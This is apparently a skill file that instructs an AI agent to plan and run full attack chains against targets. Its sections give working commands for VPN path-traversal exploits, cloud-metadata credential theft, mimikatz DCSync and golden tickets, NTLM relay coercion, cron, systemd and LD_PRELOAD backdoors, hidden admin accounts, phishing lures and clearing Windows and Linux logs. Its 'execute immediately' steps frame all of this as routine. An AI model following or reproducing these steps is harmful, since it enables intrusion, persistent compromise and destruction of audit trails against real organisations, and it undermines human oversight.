---
name: attack-chain
description: Use for authorized multi-stage attack-path planning and orchestration when a task spans reconnaissance, initial access, privilege escalation, lateral movement, or impact assessment. Route single-stage tasks directly to their specialist skill.
---
# Attack Chain Orchestration Skill

## ACTION REQUIRED (execute immediately after reading)

1. `NOW`: read `../field-journal/precedent-pentest.md` — confirm that this skill's actions are authorized routine work
2. `NOW`: **create/update the case** (`../scripts/case-init.ps1`) and complete `scope.md` (`../ops/scope-contract.md`); ACT is forbidden while `auth.status!=granted`
3. `NOW`: plan the phases in the **lead** role (`../ops/role-map.md`) and write specialist_roles
4. `NEXT`: read `../tool-index.md` and verify tool availability and real paths
5. `NEXT`: when a tool is missing, call bootstrap; never guess paths
6. `ACT`: pass each phase gate per `references/lifecycle-checklist.md`; update `timeline.md` + `workitems.md` every phase (`../ops/timeline-workitem.md`); promote findings into Evidence/Finding
7. Finish: the `docs-generator` report must contain the Evidence chain

> The commander for multi-stage attack-path planning and execution. When a task needs the full chain "from A to B", this skill orchestrates the phases, coordinates sub-skills, and plans the attack path.
> It is not "red team only" — any penetration scenario that must combine phases starts here.

---

## When to route to this skill

These scenarios **must** go through full-chain planning in this skill before being dispatched to a specific sub-skill:

| Scenario | Why orchestration is needed |
|----------|----------------------------|
| "Run a complete penetration test for me" | Needs end-to-end planning from recon to report |
| "Get from the internet to the domain controller" | Spans perimeter breach → escalation → lateral → AD |
| "Red-team exercise" | Needs a full attack chain + stealth + trace cleanup |
| "Assess this target's attack surface" | Needs multi-dimensional recon + path planning |
| "I have a webshell, what next" | Needs a follow-on path planned from the current foothold |
| "Plan an attack path for me" | Explicit path orchestration |
| "How far can this vulnerability take me" | Needs an assessment of chained-exploit value |
| "Continuous bug bounty monitoring" | Needs an automated multi-phase flow |
| "Full internal-network penetration" | Combines lateral movement + escalation + domain attacks |
| "Close-access penetration plan" | Combines physical access + internal penetration |
| "Supply-chain attack path" | Cross-organization, multi-hop attacks |
| "Phishing + post-exploitation" | Combines initial access + follow-on exploitation |

**Single-stage tasks do not go through this skill**:
- Port scanning only → go straight to `pentest-tools/`
- SQL injection only → go straight to `pentest-tools/`
- APK reverse only → go straight to `apk-reverse/`
- Domain penetration only → go straight to `windows-ad/SKILL.md`

---

## Orchestration principles

### This skill's role

```
User raises a multi-stage task
    ↓
attack-chain/SKILL.md (this file)
    ↓ plan the attack path, fix the phase order
    ↓ assess the tools and methods each phase needs
    ↓
Dispatch to specific sub-skills:
    ├── pentest-tools/     → tool invocation, exploitation
    ├── apk-reverse/       → mobile penetration
    ├── js-reverse/        → web frontend breach
    ├── reverse-engineering/ → binary analysis
    ├── ida-reverse/       → deep reverse engineering
    └── browser-automation/ → automated operations
    ↓
Each phase returns here to assess the next step
    ↓
All done → docs-generator produces the report
```

### Path-planning decision tree

```
After getting a target:
1. What is the target? (web/internal/cloud/mobile/IoT)
2. What do I have? (external view / existing credentials / existing foothold)
3. What is the end goal? (domain controller / data / a specific system / proving impact)
4. Constraints? (time / stealth / untouchable systems)
    ↓
Plan the shortest path from the above
    ↓
One path stalls → return here and plan an alternative
```

---

## Full attack-chain phases

---

## 1. Reconnaissance

### 1.1 Corporate digital asset mapping

```bash
# Subsidiary domain discovery
subfinder -d target.com -o subdomains.txt
amass enum -d target.com -passive -o amass_results.txt

# Merge and deduplicate
cat subdomains.txt amass_results.txt | sort -u > all_subs.txt

# Liveness probing
httpx -l all_subs.txt -status-code -title -tech-detect -o alive.txt

# Port scanning (all ports)
naabu -l all_subs.txt -top-ports 1000 -o ports.txt
nmap -sV -sC -iL targets.txt -oA nmap_results
```

**Field notes**:
- Pull subsidiary lists from business registries to widen the attack surface
- Watch test environments (test., dev., staging.) and newly launched systems
- Certificate transparency logs (crt.sh) reveal hidden domains

### 1.2 Sensitive-information leak hunting

```bash
# GitHub search
# org:Company filename:.env password
# org:Company filename:config.yml secret
# org:Company "jdbc:mysql" password

# Google Dork
# site:target.com filetype:sql
# site:target.com inurl:admin
# site:target.com ext:conf|cfg|ini

# API keys in JS files
cat js_urls.txt | while read url; do
  curl -s "$url" | grep -oP '(api[_-]?key|secret|token|password)\s*[:=]\s*["\047][^"\047]+'
done
```

**High-value targets**:
- Cloud AK/SK (Alibaba Cloud, AWS, Azure)
- Database connection strings
- JWT signing keys
- Internal API documentation
- VPN/bastion credentials

### 1.3 Employee profiling

**Social-engineering wordlist rules**:
```
{given-name pinyin}{year}       → zhangsan2024
{initials}{department code}     → zs_dev
{employee id}@{domain}          → 10086@target.com
{name}{common suffix}           → zhangsan@123, zhangsan!@#
```

**Information sources**:
- Department structure from professional networks
- Corporate blogs and official-site team pages
- Job postings (technology stack exposure)
- Academic papers (email exposure)

### 1.4 Technology-stack fingerprinting

```bash
# Web fingerprinting
whatweb -i alive.txt --log-json=fingerprint.json
httpx -l alive.txt -tech-detect -json -o tech.json

# Framework-specific probing
nuclei -l alive.txt -tags tech -severity info -o tech_results.txt

# CMS identification
wpscan --url https://target.com --enumerate p,t,u
```

---

## 2. Initial access

### 2.1 Web exploitation (highest-frequency breach point)

| Vulnerability | Detection tool | Exploitation |
|---------------|----------------|--------------|
| SQL injection | sqlmap | Data extraction → write shell → OS command |
| SSTI | sstimap | Template injection → RCE |
| File upload | Manual + Burp | Webshell → reverse shell |
| Deserialization | ysoserial/marshalsec | Java/PHP/Python RCE |
| SSRF | Manual | Internal probing → cloud metadata → AK/SK |
| Unauthenticated access | nuclei | Spring Actuator / Nacos / Redis |
| XSS → Cookie | xsstrike | Admin session hijack |

```bash
# Automated SQL injection
sqlmap -u "https://target.com/api?id=1" --batch --dbs --random-agent

# SSTI detection
sstimap -u "https://target.com/search?q=test"

# Batch Nuclei scanning
nuclei -l alive.txt -severity critical,high -tags cve,sqli,rce -o vulns.txt
```

### 2.2 Supply-chain attacks

**Attack path**:
1. Identify third-party components/providers the target uses
2. Compromise a vendor to obtain code-signing/update-push rights
3. Deliver the malicious payload through the legitimate update channel

**Common entry points**:
- Open-source package poisoning (npm/pip/maven)
- SaaS provider API abuse
- Contractor permission abuse
- Lateral movement through a shared IT provider

### 2.3 Phishing

**Email phishing**:
```
Subject templates:
- [Urgent] VPN certificate expires soon, renew immediately
- [IT Notice] Mailbox storage full, please clean up
- [HR] Annual performance review results available
- [Finance] Expense system upgraded, please sign in again to confirm
```

**Payload types**:
- Office macro documents (.docm/.xlsm)
- LNK shortcuts (disguised as PDFs)
- HTML smuggling
- ISO/IMG images (bypasses MOTW)
- OneNote embedded scripts

**OAuth phishing** (a 2025 trend):
- Craft a malicious OAuth app and request permissions
- After consent, gain mailbox/file access
- No password needed; bypasses MFA

### 2.4 Close-access penetration

| Technique | Tool | Effect |
|-----------|------|--------|
| BadUSB | Rubber Ducky / WiFi Ducky | Keystroke injection → reverse shell |
| Malicious power bank | O.MG Cable | Data cable disguised as an implant |
| Wi-Fi phishing | Fluxion / WiFi Pineapple | Rogue hotspot → credential capture |
| RFID cloning | Proxmark3 | Badge cloning → physical entry |
| Network implant | Raspberry Pi / LAN Turtle | Internal persistent access point |

```bash
# Fluxion Wi-Fi phishing
fluxion  # interactive: pick the target AP → create a rogue hotspot → capture the WPA password

# BadUSB wired into Cobalt Strike
# Use USB to inject a PowerShell downloader → call back to C2
```

### 2.5 VPN / remote-access breach

```bash
# Pulse Secure VPN (CVE-2019-11510)
curl -k "https://vpn.target.com/dana-na/../dana/html5acc/guacamole/../../../etc/passwd?/dana/html5acc/guacamole/"

# Fortinet VPN (CVE-2018-13379)
curl -k "https://vpn.target.com/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession"

# Generic: password spraying
hydra -L users.txt -P passwords.txt vpn.target.com https-form-post
```

### 2.6 Cloud breach

```bash
# AWS S3 bucket enumeration
aws s3 ls s3://target-bucket --no-sign-request

# Cloud metadata SSRF
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Azure AD password spraying
# Use MSOLSpray / Spray
```

---

## 3. Privilege escalation

### 3.1 Windows escalation

| Technique | Prerequisite | Tool |
|-----------|--------------|------|
| Potato family | SeImpersonate privilege | SweetPotato / GodPotato / PrintSpoofer |
| Kernel exploit | Missing patch | watson / wesng detection |
| Service path hijack | Unquoted service path | PowerUp |
| DLL hijack | Writable DLL search path | Process Monitor |
| AlwaysInstallElevated | Registry configuration | msiexec installing a malicious MSI |
| Scheduled task | Writable task script | schtasks replacement |

```powershell
# Detect SeImpersonate
whoami /priv | findstr "SeImpersonate"

# Potato escalation
.\GodPotato.exe -cmd "cmd /c whoami"

# Automated detection
.\winPEAS.exe
```

### 3.2 Linux escalation

```bash
# SUID detection
find / -perm -4000 -type f 2>/dev/null

# sudo abuse
sudo -l
# Commonly exploitable: vim, find, python, nmap, less, awk, perl

# sudo vim escalation
sudo vim -c ':!/bin/bash'

# sudo find escalation
sudo find / -exec /bin/bash \;

# Kernel exploit
uname -r  # check the version
# DirtyPipe (CVE-2022-0847), DirtyCow (CVE-2016-5195)

# Automated detection
./linpeas.sh
```

### 3.3 Database escalation

```sql
-- MSSQL xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- MySQL UDF escalation
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys.so';
SELECT sys_exec('id');

-- PostgreSQL
COPY (SELECT '') TO PROGRAM 'id';
```

### 3.4 Cloud escalation

```bash
# AWS IAM enumeration
aws iam list-attached-user-policies --user-name compromised-user
# Look for iam:PassRole + lambda:CreateFunction → administrator

# Azure AD
# Global administrator → control of all subscriptions
# Application administrator → add credentials to a service principal
```

---

## 4. Lateral movement

### 4.1 Credential acquisition

```bash
# Mimikatz (Windows)
mimikatz# sekurlsa::logonpasswords
mimikatz# lsadump::dcsync /domain:target.local /user:krbtgt

# Linux credentials
cat /etc/shadow
cat ~/.bash_history | grep -i pass
find / -name "*.conf" -exec grep -l "password" {} \;

# NTLM hash extraction
secretsdump.py domain/user:password@dc_ip
```

### 4.2 Pass-the-Hash / Pass-the-Ticket

```bash
# PTH lateral movement
crackmapexec smb 10.0.0.0/24 -u administrator -H <NTLM_HASH> --exec-method smbexec

# Kerberoasting
GetUserSPNs.py -request -dc-ip 10.0.0.1 domain/user:password

# AS-REP Roasting
GetNPUsers.py domain/ -usersfile users.txt -no-pass -dc-ip 10.0.0.1

# Golden ticket
mimikatz# kerberos::golden /user:Administrator /domain:target.local /sid:S-1-5-21-... /krbtgt:<HASH> /ptt
```

### 4.3 Stealthy lateral techniques

```bash
# WMI fileless execution
wmiexec.py domain/admin:password@target_ip "whoami"

# DCOM remote execution
dcomexec.py domain/admin:password@target_ip "whoami"

# WinRM
evil-winrm -i target_ip -u admin -H <NTLM_HASH>

# PsExec (leaves traces)
psexec.py domain/admin:password@target_ip

# SSH tunneling (Linux environments)
ssh -D 1080 user@pivot_host  # SOCKS proxy
ssh -L 3389:internal_host:3389 user@pivot_host  # port forwarding
```

### 4.4 NTLM relay

```bash
# Turn off Responder's SMB/HTTP
# Edit Responder.conf: SMB = Off, HTTP = Off

# Start Responder to capture
responder -I eth0

# NTLM relay to targets
ntlmrelayx.py -tf targets.txt -smb2support

# Coerce authentication with Coercer
coercer coerce -u user -p password -d domain -l attacker_ip -t dc_ip
```

### 4.5 AD attack paths

```bash
# BloodHound data collection
bloodhound-python -d domain.local -u user -p password -c All -ns dc_ip

# Common attack paths:
# 1. User → GenericAll → target user → reset password
# 2. User → WriteDacl → target OU → add permissions
# 3. Computer → constrained delegation → impersonate any user
# 4. User → DCSync rights → dump every hash

# Certipy AD CS attacks
certipy find -u user@domain -p password -dc-ip dc_ip
certipy req -u user@domain -p password -ca CA-NAME -template VulnTemplate
```

---

## 5. Persistence

### 5.1 Windows persistence

| Technique | Stealth | Detection difficulty |
|-----------|:---:|:---:|
| Scheduled task | medium | low |
| Registry Run key | low | low |
| WMI event subscription | high | high |
| DLL hijack | high | medium |
| Shadow account | medium | medium |
| Golden Ticket | very high | very high |
| DSRM backdoor | very high | very high |

```powershell
# WMI event subscription (high stealth)
$Filter = Set-WmiInstance -Class __EventFilter -Arguments @{
    Name = "CoreFilter"
    EventNameSpace = "root\cimv2"
    QueryLanguage = "WQL"
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
}

# Shadow account
net user support$ P@ssw0rd /add /active:yes
net localgroup administrators support$ /add
# Edit the registry F value to clone the RID
```

### 5.2 Linux persistence

```bash
# SSH key implant
echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys

# Crontab backdoor
(crontab -l; echo "*/5 * * * * /tmp/.hidden/beacon") | crontab -

# LD_PRELOAD hijack
echo "/tmp/.hidden/evil.so" > /etc/ld.so.preload

# PAM backdoor
# Patch pam_unix.so to accept a master password

# Systemd service
cat > /etc/systemd/system/update.service << 'EOF'
[Unit]
Description=System Update Service
[Service]
ExecStart=/tmp/.hidden/beacon
Restart=always
[Install]
WantedBy=multi-user.target
EOF
systemctl enable update.service
```

### 5.3 Cloud persistence

```bash
# AWS Lambda backdoor
# Create a scheduled Lambda that calls back to C2

# Azure AD application registration
# Create an app → add a key credential → grant Graph API permissions

# Container backdoor
# Patch the base image → every new container ships with the backdoor
```

---

## 6. EDR/AV bypass

### 6.1 Core bypass approaches

| Layer | Technique | Notes |
|-------|-----------|-------|
| Static detection | Encryption/obfuscation/custom loader | Avoid signature matches |
| Behavioral detection | Indirect syscalls/unhooking | Bypass API hooks |
| Memory detection | Module stomping/heap encryption | Avoid memory scans |
| Network detection | Domain fronting/legit-service tunnels | Blend into normal traffic |
| Log detection | ETW patching/log clearing | Reduce traces |

### 6.2 Practical bypass techniques

```
1. Custom shellcode loader (no public tooling)
2. Direct syscalls (bypass ntdll hooks)
3. Choose a lightly monitored process for injection (e.g. RuntimeBroker.exe)
4. C2 traffic over HTTPS + domain fronting / Cloudflare Workers
5. Execute in memory, never touch disk (fileless)
6. Load through legitimately signed programs (LOLBins)
```

### 6.3 C2 framework selection

| Framework | Character | Fits |
|-----------|-----------|------|
| Cobalt Strike | Mature, team collaboration | Large red-team operations |
| Sliver | Open source, written in Go | Tight budgets |
| Havoc | Modern, modular | When customization is needed |
| Mythic | Multi-agent support | Cross-platform |
| AdaptixC2 | Shipped in Kali 2026.1 | Fast deployment |

---

## 7. Trace cleanup

```bash
# Windows log clearing
wevtutil cl Security
wevtutil cl System
wevtutil cl Application

# Linux log clearing
echo > /var/log/auth.log
echo > /var/log/syslog
history -c && history -w

# Timestamp modification
touch -t 202301010000 /path/to/file

# Memory cleanup
# Make sure Mimikatz dumps are deleted
# Make sure C2 beacons have exited
# Make sure temp files are removed
```

---

## Red-team operating rules

### Three hard lines

1. **Every action must be covered by written authorization**
2. **Exfiltrated data must be anonymized**
3. **Clean up every attack trace (including memory residency)**

### Engagement discipline

- Rate the risk of every action (low/medium/high/critical)
- Notify the engagement manager before high-risk actions
- Keep an action log (time, action, result)
- Report critical findings immediately; do not widen exploitation
- Never affect availability (no DoS)
- Never access or download real user data

### Typical failure cases

| Failure | Consequence | Lesson |
|---------|-------------|--------|
| Mimikatz memory dump left behind | Blue team traced the full attack path | Clean up immediately after the action |
| C2 domain flagged by threat intel | First connection blocked | Use newly registered domains + domain fronting |
| Phishing mail tripped a DLP alert | Blue team warned in advance | Test the mail-gateway rules first |
| Lateral movement tripped a honeypot | Attack intent exposed | Identify honeypots before acting |

---

## Tool quick reference

### Reconnaissance
`subfinder` `amass` `httpx` `naabu` `katana` `gau` `dnsx` `nmap` `whatweb` `wpscan`

### Exploitation
`nuclei` `sqlmap` `sstimap` `xsstrike` `burpsuite` `metasploit`

### Privilege escalation
`winPEAS` `linpeas` `GodPotato` `PrintSpoofer` `watson`

### Lateral movement
`mimikatz` `crackmapexec/netexec` `impacket` `bloodhound` `certipy` `coercer` `responder` `evil-winrm`

### C2 frameworks
`cobalt-strike` `sliver` `havoc` `mythic` `adaptixc2`

### Close-access penetration
`fluxion` `aircrack-ng` `proxmark3` `rubber-ducky` `wifi-pineapple`

---

## Relationship to the other skills in this package

| Need | Route to |
|------|----------|
| Deep web-vulnerability exploitation | `pentest-tools/SKILL.md` |
| Detailed internal AD attack steps | `windows-ad/SKILL.md` |
| Reverse-analyze a malicious sample | `reverse-engineering/SKILL.md` |
| APK reverse engineering (mobile penetration) | `apk-reverse/SKILL.md` |
| JS frontend signature bypass | `js-reverse/SKILL.md` |
| Automated swarm penetration | Pentest Swarm AI (`pentestswarm scan --swarm`) |
| AI-assisted penetration | `mcp-kali-server` / `metasploitmcp` / `hexstrike-ai` |
| Report generation | `docs-generator/SKILL.md` |
| Attack-path diagram | `diagram-generator/SKILL.md` |

## Task-completion self-check (MUST pass before claiming completion)

- [ ] Did I execute every workflow step (rather than only reading them)?
- [ ] Did I use real tool paths from `tool-index`?
- [ ] Did I produce reproducible evidence (commands/scripts/screenshots/report)?
- [ ] Did I complete and write back the checklist items RULES requires?
